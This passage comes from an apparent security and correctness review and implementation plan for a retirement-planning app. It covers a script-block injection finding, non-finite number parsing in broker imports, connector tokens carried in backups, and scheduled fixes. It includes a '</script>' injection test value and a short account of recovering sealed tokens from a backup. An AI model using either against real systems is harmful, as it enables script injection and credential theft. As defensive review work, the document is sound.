- **Verifier's assessment:** Confirmed. dashboard.py:33-46 builds data_script with json.dumps, which does not escape '&lt;' or '/'. Line 44 is HOLD, and line 188 places __DATA_SCRIPT__ inside &lt;script>, so an account display name or symbol containing '&lt;/script>' closes the block. HOLD is built at 426-440 from c['positions'] with display_account(acct) and the raw symbol. The client-side renderer (266-275) does escape with safeText, so the only HTML sinks are the script break and the template substitutions. _esc (299-300) is applied to the couple names. ss_claim (316) uses the raw n1 and n2. __PRICES__, __STATE__ and __SS_CLAIM__ are substituted unescaped (340-357), and prices_str (567) joins PRICE_CACHE keys. Whether a symbol that cannot be priced lands in PRICE_CACHE was not traced. The substitution is a sequential str.replace, so a value containing a later placeholder token would also be expanded, which is a minor point. workbook_routes.py:624-637 serves /files/&lt;path> through send_from_directory inline (REMOTE_OK). security_headers.py:22-24 confirms PLANNER_CSP script-src 'self', so the served copy is largely contained, as the finding says. The main exposure is opening the file locally over file:// with no CSP. Nicknames and state are the user's own settings (self-injection) unless they come from an imported plan file. Low is appropriate.
- **Recommendation (after verification):** As proposed. Escape '&lt;', '>' and '&' as the JSON escapes `<`, `>` and `&` in the json.dumps output, or move the data into &lt;script type="application/json"> and read it with JSON.parse. Apply _esc to __STATE__, __PRICES__ and both names in ss_claim. Consider single-pass substitution (re.sub with a mapping) so a value cannot inject a later placeholder. Add a regression test that builds with an account name of '&lt;/script>&lt;b>x'.
- **Linked implementation items:** W2-17

### R1214-SEC-12 — Broker activity and 1099-B parsers accept 'nan' and 'inf' as quantities, prices and amounts, and NaN lots and sales flow into holdings

- **Expert:** security (security pass) · **Category:** input-validation / type confusion · **Severity:** low · **Confidence:** high
- **Inspection status:** finding_identified · **Verification status:** partially_confirmed
- **Relation to panel findings:** new
- **Evidence:**
  - `src/broker_activity/normalized.py:29-36` — number() is a bare float(). 'nan', 'inf' and '1e999' are accepted. E*Trade (etrade.py:84-86) and Vanguard (vanguard.py:80-88) use it.
  - `src/broker_activity/fidelity.py:59-65,107-113` — Its own _num has the same behaviour. A NaN quantity passes 'if not quantity' because NaN is truthy, and price becomes abs(amount/NaN), which is NaN.
  - `src/broker_1099b/normalized.py:31` — The 1099-B number parse is a bare float() after stripping.
  - `src/broker_import.py:62-93` — plan_import copies r['quantity'] and r['price'] into new lots with no finiteness check.
  - `src/server/request_limits.py:25-30` — finite_float exists (PR-13) but is used only on the sale confirm and replace bodies, not by the file parsers.
  - `src/money.py:76` — The strict parser rejects non-finite values. The broker parsers do not use it.
- **Threat scenario:** Attacker: the author of a malformed or crafted broker export, or a damaged download, that the owner or a member imports through /api/sales/broker/preview and commit (REMOTE_OK). A cell of 'nan' or 'inf' in Quantity, Price or Amount is parsed and committed as lots, sales or income.
- **Impact:** The plan's holdings and sales can be corrupted with NaN or infinity. Python's json.dumps writes NaN, which browser JSON.parse rejects, so pages and the build can break. Tax and realized-gain figures become NaN. Effects are limited to the importer's own plan. This was a coverage-row gap in the system review, not raised as a finding there.
- **Proposed fix:** Make normalized.number and fidelity._num reject non-finite values with a ValueError, which is already turned into a per-line error. Do the same in broker_1099b/normalized.py, or route all three through money.parse_strict_number. Add regression rows with 'nan' and 'inf' for each broker parser.
- **Verifier's assessment:** Mostly confirmed, with one wrong citation. broker_activity/normalized.py:29-35 number() is a bare float(), so 'nan', 'inf' and '1e999' are accepted. vanguard.py:80-87 and etrade.py:83-86 use it. fidelity.py:59-65 _num behaves the same. At 107-113, 'if not quantity' lets NaN through because NaN is truthy, and the price becomes abs(amount/NaN). Correction: broker_1099b/normalized.py:31 is not vulnerable. parse_money first requires is_money(), and the _MONEY regex at line 18 needs digits, so nan and inf are rejected. The real 1099-B gap is broker_1099b/etrade_gl.py:54-59 _qty, a bare float() on share quantity. Reaching storage is now confirmed: broker_import.commit writes the new lots with sales_confirm._fmt (sales_confirm.py:27-28, '%.8f' % x), which produces the string 'nan' or 'inf' into the holdings shares and purchase_price columns (broker_import.py:370-374). `lot['price'] or 0.0` keeps NaN because NaN is truthy. request_limits.finite_float (25-30) is used only in sales_routes.py:215, 229-230 and 379, not by the parsers. money.py:76 rejects non-finite values but the broker parsers do not use it. The impact stays within the importer's own plan. Low is right. The system review raised this only as an open question (line 1856 and coverage row 130), so it is not a duplicate.
- **Recommendation (after verification):** Make broker_activity normalized.number, fidelity._num and broker_1099b/etrade_gl._qty reject non-finite values with ValueError, for example via math.isfinite or money.parse_strict_number. The parsers already turn ValueError into a per-line error. Add regression rows with 'nan', 'inf' and '1e999' for each parser. Drop the broker_1099b/normalized.py:31 citation.
- **Linked implementation items:** W1-14

### R1214-SEC-13 — Gateway backups copy each member's whole app.db, including the DPAPI-sealed Monarch refresh and access tokens; the recorded 'credential exclusion from backups' covers only the OneDrive tool

- **Expert:** security (security pass) · **Category:** secrets-in-backups / disclosure · **Severity:** low · **Confidence:** medium
- **Inspection status:** finding_identified · **Verification status:** confirmed
- **Relation to panel findings:** new
- **Evidence:**
  - `src/gateway/backup_store.py:213-259` — app_bytes = sqlite_bytes(app_db) is added whole as users/&lt;uid>/app.db. No settings are filtered out.
  - `src/secrets_store.py:26-29,182-189` — In remote mode, secrets (MACHINE_KEY 'secrets.machine') are base64 machine-scope DPAPI blobs stored in the worker's own app.db.
  - `src/monarch_connector.py:250-255` — The Monarch access and refresh tokens are stored through secrets_store.set_secret.
  - `src/dpapi_machine.py:9-12` — Any local account on the host can unprotect a machine-scope blob it can read. The entropy is the fixed string 'RetirementSystem|&lt;name>'.
  - `documentation/SECURITY_MODEL.md:80,135,137` — The security model lists 'credential exclusion from backups' as tested. F-11/F-12 cover tools/backup_to_onedrive.py. SEC-08 notes that `ops key export` writes a plain offline copy of the backup key.
  - `tests/test_backup_excludes_credentials_and_secrets_regression.py:1-7` — The exclusion test covers only tools/backup_to_onedrive.py.
- **Threat scenario:** Attacker: someone who gets a gateway backup archive and the backup key (the exported plain copy, or the sealed file on the host), and who can run code under any account on the server host. Examples: a host administrator, or anyone who compromises any local account once the key leaks. They decrypt the archive, read secrets.machine from a member's app.db, and call CryptUnprotectData. Second scenario: restoring an older archive brings back tokens the member had since disconnected or revoked locally. Off the host the blobs cannot be opened.
- **Impact:** A Monarch refresh token is a long-lived read credential to the member's aggregated financial accounts at every linked institution. The documentation overstates how far credentials are kept out of backups.
- **Proposed fix:** Remove the secrets.machine and monarch.* keys from the app.db image before archiving. For example, back up to :memory:, DELETE those settings rows, then serialize. On restore, keep the live workspace's current secrets rows. Correct SECURITY_MODEL section 5 to say which backups exclude credentials, and add a gateway-side test.
- **Verifier's assessment:** Code path confirmed. In gateway/backup_store.py:213-259 the whole app.db (local_state/app.db, line 37) is read with sqlite_bytes and added as users/&lt;uid>/app.db with no filtering. Restore (332-404) replaces app.db whole, so an older archive brings back older secret rows. secrets_store.py:29 puts MACHINE_KEY 'secrets.machine' in the worker's app.db, and set_secret (184-189) stores base64 machine-scope DPAPI blobs there. monarch_connector.py:250-255 stores the access and refresh tokens through set_secret. dpapi_machine.py:1-12 documents that any local account can unprotect a blob it can read, and that the protection is the ACL on app.db. SECURITY_MODEL.md:80 lists 'credential exclusion from backups' as tested. tests/test_backup_excludes_credentials_and_secrets_regression.py:1-7 covers only tools/backup_to_onedrive.py, so the documentation overstates the scope. The incremental risk is small. Archives are AES-256-GCM encrypted (SECURITY_MODEL.md:59). The key is DPAPI-sealed and ACL'd to Administrators and SYSTEM (line 137). The blobs open only on the same host. A host administrator can already read the live app.db directly. The new exposure is narrow: someone holding an archive plus the exported plain key copy plus any non-admin local account on the host, or a restore bringing back a token the user had disconnected locally without a server-side revoke. Low is appropriate. Whether disconnect revokes the token server-side was not checked.
- **Recommendation (after verification):** Either strip the secrets.machine and secrets.names rows (and any monarch.* token rows) from the app.db image before archiving, and keep the live secret rows on restore, or document clearly that gateway backups carry DPAPI-sealed connector tokens. Either way, correct SECURITY_MODEL.md line 80 to say that 'credential exclusion from backups' applies to tools/backup_to_onedrive.py only, and add a gateway-side test that matches whichever behaviour is chosen.
- **Linked implementation items:** W1-13, W2-18

---

## 6. Options and tradeoffs

The options for each finding are listed in section 5. This section covers the choices that shape several work items, or that need a decision from the owner or a professional.

**D1. Where balance imports are guarded (R1214-ARC-01, absorbing R1214-QA-01).**

| Option | Correctness | Effort | Maintenance | Regression risk |
|---|---|---|---|---|
| A. One shared guard module, written with only the Python standard library and used by both stores, plus a test that both behave the same | Closes the gap and stops the two copies drifting apart again | Medium | Best: one rule set | Low to medium: exports accepted today may be refused |
| B. Copy Financial Insight's guards into the planner importer | Closes the gap now | Small | Two copies remain and will drift again | Low |
| C. Keep a single balance store (the plan file), with Financial Insight reading it or mirroring it only | Closes the gap at the source | Large | Simplest in the long run | Medium: changes how Financial Insight stores data |

Chosen: **A**, with C kept as a longer-term simplification. Conflict record C3 explains how the urgent future-date ceiling is kept from waiting on the refactor.

**D2. The CSV-write switch and the always-allow permission shims (R1214-ARC-02; affects R1214-UX-01 and R1214-UX-02).**

| Option | Benefit | Cost and risk |
|---|---|---|
| A. Remove the switch and its inline checks, and document that remote isolation depends on the separate worker process, the confined workspace and the route allow-list | The code stops promising a control it does not have | A wide change across about 45 route handlers, though the runtime risk is low |
| B. Make the switch real: load it from settings, class Plan Data forms and snapshot restore as plan writes, and add a contract test | Gives the owner a real read-only mode | New refusals appear on paths that never had them; needs a settings key and an admin toggle |
| C. Keep the shims and only correct the documents | Least work | The dead logic keeps growing |

This is an owner decision (W0-01). The document corrections are needed whichever option is chosen, and they ship in Wave 1 (W1-11).

**D3. Monte Carlo engine of record (R1214-FIN-01).**

| Option | Accuracy | Speed | Disclosure |
|---|---|---|---|
| A. Use the exact scalar engine when the vectorized result is below a threshold or the base plan has a shortfall | High | Slower builds, but only for at-risk plans | Honest |
| B. Change the vectorized replay so each sampled path must fund the full need, then rerun the paired-path study | Fixes the number itself | Fast | Moves golden results and optimizer choices |
| C (stop-gap). Give the "tolerance bounded" label only when the headline is at least about 95% | The number is unchanged | No change | Honest labels |

Chosen: C now (W1-08). Choosing between A and B is a planner and owner decision (W0-03), implemented in W4-07.

**D4. Medicare premium defaults (R1214-FIN-04).** Option A takes Part B from the dated reference row and is the most accurate. Option B adds a flag for out-of-date values. Option C means updating the defaults by hand each year. Chosen: A (W1-06) plus B's flag (W2-06). Part D stays a household input. The parser fallbacks for Part D ($40 against the schema's $55) and for the out-of-pocket cap (8000 against the schema's $10,000) are aligned with the schema in the same item. The Part G / Medigap default of $0 is kept as a planner assumption (section 11).

**D9. Financial Insight tax on realized gains (R1214-FIN-07).**

- **Option A** prices the gains incrementally on the income stack after deductions.
- **Option B** prices from the latest build's projection row. It is more consistent with the Planner, but only once the build's seeded ledger gains are netted out. Without that netting, it can double count gains or ignore modelled gains in the 0% band.

Both options must price the gains incrementally: tax with the gains minus tax without them. That includes the gains' effect on taxable Social Security and on the senior-deduction phase-out.

Chosen: Option B where a build exists, once the netting is defined; otherwise Option A (W3-07).

**D5. Inherited IRAs (R1214-FIN-05).** Option A adds new account types throughout the engine; it is broad and needs a CPA to review the rules. Option B adds a notice and a scheduled income stream that users fill in themselves. Option C declares inherited IRAs out of scope. Chosen: B now (W4-05). A follows only if the owner confirms inherited accounts are in scope (W0-05).

**D6. Session activity in remote mode (R1214-UX-03).** Counting scrolling as activity prevents people being signed out while they read. It also loosens the rule that background polls do not keep a session alive. Security decides (W0-02) before W2-07.

**D7. Loopback port binding (R1214-ARC-03).** Reserving the port exclusively by default (option 1) is safer, but a quick restart may report the port as busy. Checking identity before handing over a token (option 2) covers the case where another process got there first. Chosen: both. The project already applies this pattern to workers and the gateway.

**D8. Duplicate handling in "Add without replacing" transaction imports (R1214-QA-03).** Keeping identical rows from the same file matches replace mode and the Monarch merge, but repeated uploads of overlapping files would then count rows twice. Keeping today's behaviour and saying so in the preview is the alternative. The owner must say which behaviour is intended (W0-05).

---

## 7. Recommendation

1. **Fix data integrity first.** Implement D1 option A (W1-01) and a plan-side purge for rows already damaged (W1-02).
2. **Fix financial correctness in parallel code changes, but re-pin golden results only once and in order** (W1-03 to W1-07, then W1-09), after planner sign-off.
   - **Survivor start age.** The survivor start-age and switch assumption waits for the benefits review (W0-04). If that answer changes the assumption, a second, separate re-pin is accepted (W4-10). W1-09 does not wait for it.
   - **Portability.** Until the estate attorney signs off the arithmetic, the portability input carries a notice that portability is always assumed (W1-05, then W4-09).
   - **Estate exemption.** The fix is more urgent while next year's rows are in the dataset (W1-04).
   - **Monte Carlo label.** The stop-gap ships now (W1-08).
3. **Make the remote and privacy statements true now** (W1-10 to W1-12). Then take the owner decisions W0-01 and W0-02, and do the remote-access work in Wave 2:
   - reserve ports exclusively (W2-01);
   - resolve the CSV-write switch (W2-02);
   - gate tax items on the server (W2-03);
   - harden dismissals and their tests (W2-04, W2-05);
   - add session warnings (W2-07);
   - stop the plain-HTTP price fallback (W2-08).
4. **Make accessibility fixes in Financial Insight and the nav** in Wave 3.
5. **Do maintenance work** in Wave 4: dependency declarations, pruning of recovery copies, dead fallbacks, and the gated financial items.
6. **Track every deferral.** Add BACKLOG rows and an automatic check that moves plans out of `future/` once they ship (W1-12). The documentation drift found here (DOC-02, DOC-04, DOC-05) should not come back.

The target design (section 8), the waves (section 9) and the validation plan (section 10) all follow this recommendation.

---

## 8. Target design

**Boundaries and shared code**

- **Balance-import guard.** One module, standard library only, imported by `src/monarch_balances_import.py` and `financial_trends_reporter/balance_store.py`. It applies, in order: header and column checks, finite values, an empty file, staleness (latest date before yesterday), a future ceiling (latest date after tomorrow), an account drop of more than 20%, and the rename policy (full match moves; partial match is held). Each store keeps its own persistence. The planner's `MonarchRepo.migrate_renames` copies the old key's rows before deleting them, or holds the rename, and never deletes them silently. `compare_same_source` behaves as today.
- **Plan-side purge.** A small service and route that removes balance rows dated after tomorrow from the plan file, records the action, and re-runs the Financial Insight mirror. It is available in remote mode to the workspace owner.
- **Operator capability.** One server-side predicate, for example `is_operator_session()`, true on the desktop and false in remote mode. Providers and routes for install-wide tasks (tax-law values, system configuration) use it. It replaces `attention_routes._skipped`, which currently depends on a permission everyone has. What happens to the CSV-write switch follows decision W0-01.
- **Listener binding.** `LocalHTTPServer` reserves its port exclusively by default (`allow_reuse_address=False`, plus `SO_EXCLUSIVEADDRUSE` on Windows). `open_running_app` checks the listener's identity before sending the local token. A busy Financial Insight remote port (5058) is a startup error.
- **Financial Insight to planner import boundary.** A test lists which `src` modules and public names Financial Insight may import. Private names are moved behind public functions.

**Calculation flows**

- **Survivor benefit:**
  - When the deceased had claimed, the base is max(PIA, the deceased's actual benefit), age-reduced using the survivor full-retirement-age table.
  - The RIB-LIM ceiling of max(deceased's actual benefit, 82.5% of PIA) applies only when the deceased's benefit is below PIA. A deceased who claimed after full retirement age therefore keeps the delayed credits: a survivor at full retirement age gets 1.24 × PIA when the deceased claimed at 70.
  - Three assumptions go to the benefits review in W0-04: the start at 60, the reduction locked for life, and the missing switch from the survivor's own benefit to an unreduced survivor benefit. Any resulting change is W4-10.
- **Estate:**
  - The default exemption is the value for `plan_start` (`indexed_value` or `lookup_or_earliest` at `plan_start`), not `latest_value`. This also fixes the understatement that a missing current-year row would cause.
  - When portability is off and the first death falls before the terminal year, the survivor's exemption is their own indexed exclusion only. That arithmetic waits for attorney sign-off; a notice covers the meantime.
- **Medicare:**
  - A blank Part B takes the dated `part_b_base_premium_monthly` row for each projection year, indexed after the last row. An explicit plan value overrides it.
  - The parser reads Part D, Part G and the out-of-pocket cap through the schema-default helper `_nd` (`src/data_io.py:353-363`), so a blank row gives the schema's $55, $0 and $10,000.
- **Charitable Giving and RMD Audit sheets:**
  - The Charitable Giving sheet is generated from `qcd_eligible_from_year` per member, `qcd_annual_limit(plan_start)` and the IRC 170(p) rules. No literal years or limits remain.
  - The RMD Audit sheet uses each member's own `h_rmd_start_age` or `w_rmd_start_age`.
  - No use of the single `c['rmd_start_age']` for member 2 remains in `src/reporting`.
- **Monte Carlo label:** "tolerance bounded" requires a funded base plan and a headline of at least about 95%. Otherwise the label says the figure is approximate and may be optimistic.
- **Financial Insight tax on realized gains:**
  - **Incremental pricing.** The gains are priced as tax with them minus tax without them. Taxable Social Security and the senior-deduction phase-out are recomputed with the gains, as the engine's `ss_extra_from_gain` does.
  - **Where a build exists,** the base is the latest build's projection row for the year, after netting:
    - the build's seeded ledger gains are taken out (short-term gains sit inside `taxable_inc`, long-term gains in the LTCG layer);
    - the place of the modelled cascade gains in the stack is stated.
  - **Without a build,** the base is the income stack minus the standard deduction, the age-65 add-ons and the senior deduction, priced on the same incremental basis.

**User interface**

- **Needs your action:**
  - errors are shown to the user;
  - focus moves to the next item or the list heading after a dismissal;
  - the dispatcher reports any rejected async action;
  - tax items are hidden server-side from sessions that are not the operator's;
  - the desktop hand-off says plainly when the Admin app is not running.
- **Nav status vocabulary:** Missing, Needs your action, Edited, Out of date. Every badge has screen-reader text, a state and an action can show together, and the Plan Status heading matches the nav label.
- **Remote session warning:** one module shared by the planner and Financial Insight. It updates text in place, keeps the button element, counts scrolling as activity if W0-02 allows it, and warns before the 12-hour absolute limit.
- **Financial Insight:**
  - the account picker becomes a native `<dialog>`;
  - checkbox state is updated in place, and errors show inside the dialog;
  - greys come from the shared `--muted` and `--ink` tokens;
  - there is a `<main>` landmark and a skip link;
  - the More menu becomes a disclosure.

**Validation and errors.** User-facing messages depend on the mode. Desktop messages name the desktop icon. Remote messages say "contact your administrator". Technical detail goes in `technicalDetail`.

**Persistence.**

- All recovery-copy prefixes (`before_snapshot_restore_`, `before_blank_`) are pruned with the same `retention_count`, keeping the newest copy of each kind.
- Dismissals stay in `plan_meta`.
- Attention timestamps are parsed as timezone-aware datetimes before they are compared.

**Tests to add**

- the balance guards run the same on both stores;
- a planner-side future-date regression test;
- a test that renames are held rather than deleted;
- survivor benefit results pinned against SSA POMS examples, including a deceased who claimed at 70 (unchanged at full retirement age);
- tests that portability on and off give different results, using the $25M ($4.0M against $0) and $35M ($8.0M against $2.0M) survivor-estate pins and replacing today's tests that pin them as equal;
- the estate-exemption default with the clock or `plan_start` pinned (or a fixture dataset), including a missing current-year row;
- Part B taken from the reference row, and blank Part D and out-of-pocket rows giving the schema defaults;
- the QCD row on the Charitable Giving sheet, and the per-member RMD Audit column for a couple born in 1959 and 1960;
- the Financial Insight gains tax: the $90,000 pension and $50,000 gains case, a Social Security torpedo case, and a netting case;
- Monte Carlo labels for a plan that is funded but at risk;
- tests that the Admin app and Financial Insight listeners reserve their ports exclusively;
- the attention branches, with `today` and the dashboard data pinned;
- a remote view-only dismissal is refused;
- dependency manifests agree;
- a design-token limit on the Financial Insight stylesheet;
- a check that moves documents out of `future/` once their plans ship.

**Documentation.**

- The README separates two setups: no gateway (only the Financial Insight sign-in is reachable from outside) and with the gateway (members use their own planner, and admins reach `/gateway/admin`).
- The README gains passkey sign-in and the corrected lost-phone steps.
- DESIGN §3.3, §3.6 and the CORS lines are corrected.
- SECURITY_MODEL PR-07 is corrected, the passkey set-up limit is added as an open item, and Last verified is updated.
- The generated references state that they cover only the planner.

**Assumptions and migrations.**

- **Plans that already hold future-dated rows:** one-time purge through W1-02, with a visible warning until it is done.
- **Plans with an explicit Part B of $185:** this value is treated as explicit, and a migration notice is shown rather than silently overriding it.
- **Golden results:** re-pinned once per wave in a single ordered item (W1-09), with planner sign-off under FINANCIAL_METHODS D8. If the W0-04 benefits answer changes the survivor start-age or switch assumption, a second re-pin for that change alone is accepted (W4-10).
- **Workbooks built while FIN-08 is live:** builds from 2026-11-28 to 2026-12-31 keep the overstated estate exemption. They need a rebuild after W1-04. Whether the app should flag them is an owner decision (section 11).
- **Plans with a blank out-of-pocket row:** the cap rises from $8,000 to $10,000. This changes results only where the wellness detail budget exceeds $8,000.

---

## 9. Implementation waves

Each item below lists its change, findings, dependencies, priority, effort, risk, owner, parallel group, model and effort, expected usage, validation and exit criteria. Items in **different parallel groups within one wave can run at the same time**. Items in the same group run in the order listed, because they share files or results.

Usage is given relative to a 5-hour Pro-plan session: light, moderate or heavy. These are estimates, not token counts. **Check `/usage` against them as the plan runs.** Items likely to cost far more than the others are marked **[expensive]**, with a way to narrow the work.

### Wave 0 — Decisions and professional review (no code; these gate the items named)

- **W0-01. Owner decision: the CSV-write switch and the operator capability.**
  - Findings: ARC-02, UX-01.
  - Choose between options A and B in D2. Confirm that tax-law items are operator-only.
  - Depends on: none. Priority: P1. Effort: S. Risk: none. Owner: owner with architect. Group: Z0.
  - Model: Opus, medium. Usage: light (reading this report).
  - Exit criteria: the decision is recorded in DESIGN §3.3 and BACKLOG.
- **W0-02. Security decision: what counts as session activity.**
  - Findings: UX-03.
  - Depends on: none. Priority: P2. Effort: S. Owner: owner with architect. Group: Z0.
  - Model: Opus, medium. Usage: light.
  - Exit criteria: the policy is written next to the comment at `src/gateway/app.py:331-333`.
  - **Decided 2026-12-16 (owner):** key presses, clicks and taps, the tab coming back into view, and scrolling (wheel, trackpad or scroll bar) count as activity, turned into at most one gateway touch a minute. Background polls never count. The 15-minute idle and 12-hour limits are unchanged. Written in `src/gateway/app.py` and `frontend/shared/session_warning.js`.
- **W0-03. Planner and owner decision: Monte Carlo engine of record, option A or B.**
  - Findings: FIN-01.
  - Depends on: W1-08. Priority: P2. Effort: S. Owner: owner with financial planner. Group: Z0.
  - Model: Opus, high. Usage: light.
  - Exit criteria: the decision is recorded in FINANCIAL_METHODS C3/R13 and BACKLOG QA-006.
- **W0-04. Professional review routing.**
  - Findings: FIN-02, FIN-03, FIN-05.
  - **Estate attorney:** B2/B3 and the portability arithmetic, including the case with portability off and a credit-shelter trust.
  - **Benefits counselor:**
    - The survivor benefit formula: the conditional RIB-LIM form in section 8, with the base kept at the deceased's benefit including delayed credits when the deceased claimed after full retirement age.
    - The forced start at 60 and the reduction locked for life.
    - Whether the model should let a survivor take their own benefit first and switch to an unreduced survivor benefit at survivor full retirement age.
  - **CPA:** the inherited-IRA rules (RBD, eligible designated beneficiaries), and the senior deduction for a qualifying surviving spouse.
  - The planner review in section 14 does not replace any of these reviews. Its position on the survivor formula was relayed with a correction and is recorded there.
  - Depends on: none. Priority: P1. Effort: S (to send). Owner: owner. Group: Z0.
  - Model: n/a.
  - Exit criteria: questions are sent, and the answers are recorded in FINANCIAL_METHODS. Any answer that changes the survivor start-age or switch assumption opens W4-10.
- **W0-05. Owner scope decisions.**
  - Findings: FIN-05, QA-03.
  - Are inherited accounts in scope? Is merging identical rows within one file intended policy for "Add without replacing"?
  - **Decided 2026-12-16 (owner):** inherited accounts are partly in scope: a notice (N11) plus a manual inherited-distribution income stream (D5 option B); option A only if that changes. Identical rows inside one file are not merged: they are separate purchases, as in Replace all (W4-04, option 1 of QA-03).
  - Depends on: none. Priority: P3. Effort: S. Owner: owner. Group: Z0.
  - Model: n/a.
  - Exit criteria: the decisions are recorded in BACKLOG.

### Wave 1 — Data integrity, financial correctness, truthful disclosures

- **W1-01. Shared balance-import guard, used by both stores.**
  - Findings: ARC-01 (absorbs QA-01).
  - The planner rejects batches with a latest date after tomorrow and records them as "rejected". Partial renames are held, and the old key's rows are copied before any delete. Add a test that both importers behave the same, plus planner-side regression tests through the extractor file, the browser upload and the connector.
  - Depends on: none. Priority: P1. Effort: M. Risk: low to medium. Owner: architect with quality. Group: A.
  - Model: Opus, high. Usage: moderate. The context is driven by `balance_store.py`, `monarch_balances_import.py`, `monarch_repo.py`, `reconcile.py` and their tests.
  - Validation: section 10, V-A1.
  - Exit criteria: a row dated 2099 is rejected on all three planner paths; a partial rename is held; the shared-behaviour test exists.
- **W1-02. Plan-side purge for future-dated rows, with a warning.**
  - Findings: ARC-01.
  - Depends on: W1-01. Priority: P1. Effort: S–M. Risk: low. Owner: architect. Group: A.
  - Model: Sonnet, medium. Usage: light to moderate.
  - Validation: a plan with a seeded 2099 row is cleaned; the Financial Insight mirror succeeds on its next run.
  - Exit criteria: the purge is reachable from the UI, including in remote mode, and is recorded.
- **W1-03. Survivor Social Security formula and survivor full retirement age.**
  - Findings: FIN-03.
  - Depends on: W0-04 (review of the fix, which can run alongside). Priority: P1. Effort: M. Risk: low to medium. Owner: financial planner. Group: B.
  - The formula is the conditional form in section 8: the RIB-LIM ceiling applies only when the deceased's benefit is below PIA. The start-age and switch assumption is not changed here; that is W4-10, after W0-04.
  - Model: Opus, high. Usage: moderate. Hand-computed pins for 9 age combinations.
  - Validation: V-F3.
  - Exit criteria: pins match SSA POMS examples. Nothing changes when the survivor starts at or after full retirement age, and that includes a deceased who claimed at 70 (1.24 × PIA kept).
- **W1-04. Estate exemption default taken at `plan_start`.**
  - Findings: FIN-08.
  - Change both parse paths, and check notice N6.
  - Timing: the defect is live on the review date and clears for new builds on 2027-01-01. It comes back each year once next year's rows are added. Doing the fix before 31 December avoids further affected workbooks. Workbooks built from 2026-11-28 need a rebuild either way.
  - Depends on: none. Priority: P2. Effort: S. Risk: low. Owner: financial planner. Group: C.
  - Model: Sonnet, medium. Usage: light.
  - Validation: V-F8. The test pins the clock or `plan_start`, or uses a fixture dataset.
  - Exit criteria: a 2026 couple with a blank exemption has a $30,000,000 exemption when the dataset also holds a 2027 row. A missing current-year row does not understate the exemption.
- **W1-05. Interim portability notice.**
  - Findings: FIN-02.
  - Show "portability is always assumed" next to the input and in the workbook. No change to the arithmetic.
  - Depends on: W1-04. Priority: P1. Effort: S. Risk: low. Owner: financial planner with usability. Group: C.
  - Model: Sonnet, medium. Usage: light.
  - Validation: the notice renders on the estate sheet and the input.
  - Exit criteria: no output says "portability off" without the notice.
- **W1-06. Part B default from the dated reference row; Part D and out-of-pocket fallbacks match the schema.**
  - Findings: FIN-04.
  - Read Part D, Part G and the out-of-pocket cap through `_nd`. Blank out-of-pocket fixtures may move in the W1-09 re-pin.
  - Depends on: none. Priority: P2. Effort: S–M. Risk: low. Owner: financial planner. Group: D.
  - Model: Sonnet, high. Usage: light to moderate.
  - Validation: V-F4.
  - Exit criteria: a blank-premium 2026 plan prices Part B at $202.90 × 12 per enrollee. A blank plan yields `partd` = 55 and `oop` = 10000.
- **W1-07. Charitable Giving sheet generated from the engine's functions, and a reporting-layer sweep of RMD and QCD ages.**
  - Findings: FIN-06, FIN-09.
  - Also reword "Post-RMD — no conv" in the same file. Make the RMD Audit sheet use each member's own RMD start age. Grep `src/reporting` for other uses of `c['rmd_start_age']` for member 2.
  - Depends on: none. Priority: P2. Effort: S. Risk: low. Owner: financial planner. Group: E.
  - Model: Sonnet, medium. Usage: light. Keep the sweep to a grep list rather than reading each sheet builder in full.
  - Validation: V-F6.
  - Exit criteria: no literal "2037" or "$108K" is left in `src/reporting`, and no use of `c['rmd_start_age']` for member 2 remains there.
- **W1-08. Monte Carlo label stop-gap (D3 option C).**
  - Findings: FIN-01.
  - Add a funded-but-at-risk household shape to the label test. One run is needed to find that shape.
  - Depends on: none. Priority: P1. Effort: S–M. Risk: low (labels only). Owner: financial planner with quality. Group: F.
  - Model: Opus, high. Usage: moderate. Finding the shape may take a few test runs.
  - Validation: V-F1.
  - Exit criteria: no plan with a headline under about 95% is labelled "tolerance bounded".
- **W1-09. Ordered golden-result re-pin and planner sign-off.**
  - Findings: FIN-03, FIN-04, FIN-08, and FIN-01 if the KPI label is pinned.
  - Re-pin in this order: W1-04, then W1-06, then W1-03. Record each change in GOLDEN_MASTER_CHANGELOG.
  - This item does not wait for the W0-04 benefits answer on the survivor start age or the own-benefit-first switch. If that answer changes the assumption, a second FIN-03 re-pin is accepted and runs as W4-10.
  - Depends on: W1-03, W1-04, W1-06, W1-08. Priority: P1. Effort: M. Risk: medium. Owner: quality with financial planner. Group: G (alone).
  - Model: Opus, high. Usage: **heavy [expensive]**. Repeated cycles of running tests and fixing. To narrow it, re-pin one change at a time and run only the golden-master tier at first.
  - Validation: every golden change is explained by one of the three fixes.
  - Exit criteria: planner sign-off is recorded.
- **W1-10. README rewrite for the household.**
  - Findings: DOC-01, DOC-03, DOC-09, DOC-10.
  - Describe the two setups for remote access, passkey sign-in, the lost-phone steps (remove the passkey and reset the password), the Monarch hosts contacted, and a labelled section for the person who runs the install.
  - Depends on: none (DOC-02's facts are already known). Priority: P1. Effort: S–M. Risk: low. Owner: documentation. Group: H.
  - Model: Sonnet, medium. Usage: light.
  - Validation: V-D1.
  - Exit criteria: the README's exposure statements match `src/gateway/app.py`, and the lost-phone steps match the runbook.
- **W1-11. Corrections to DESIGN, CONTRIBUTING and SECURITY_MODEL.**
  - Findings: DOC-02, DOC-07, ARC-02 (documents only), DOC-05 (DESIGN wording).
  - DESIGN §3.6 heading, verdict and folder. CONTRIBUTING:209 and its test paths. DESIGN §3.3 and the CORS lines 1016-1017. SECURITY_MODEL PR-07 marked "inert switch". "failed or stalled Monarch imports".
  - Depends on: none. Priority: P1. Effort: S. Risk: low. Owner: documentation. Group: I.
  - Model: Sonnet, medium. Usage: light to moderate. DESIGN.md is large: read it by section.
  - Validation: grep finds no "NO-GO", "not yet merged" or wildcard CORS claims.
  - Exit criteria: as validated.
- **W1-12. Tracked-work cleanup and an automatic check for shipped plans.**
  - Findings: DOC-04, DOC-05.
  - Move the two shipped plans to the archive and delete the stale BACKLOG row. Add BACKLOG rows for the PR #590, #595 and #578 deferrals and for every item from this review that is deferred. Add the passkey set-up attempt limit to SECURITY_MODEL's open items and update Last verified. Regenerate the index. Add the check.
  - Depends on: W1-11 (shares SECURITY_MODEL). Priority: P2. Effort: S–M. Risk: low. Owner: documentation with quality. Group: I.
  - Model: Sonnet, medium. Usage: light to moderate.
  - Validation: V-D4.
  - Exit criteria: `future/` lists only work that has not been built, and the check fails on a planted stale status.
- **W1-13. Make the security records match the code (security pass).**
  - Findings: SEC-02 (records only), SEC-13 (records only), SEC-04 (records only).
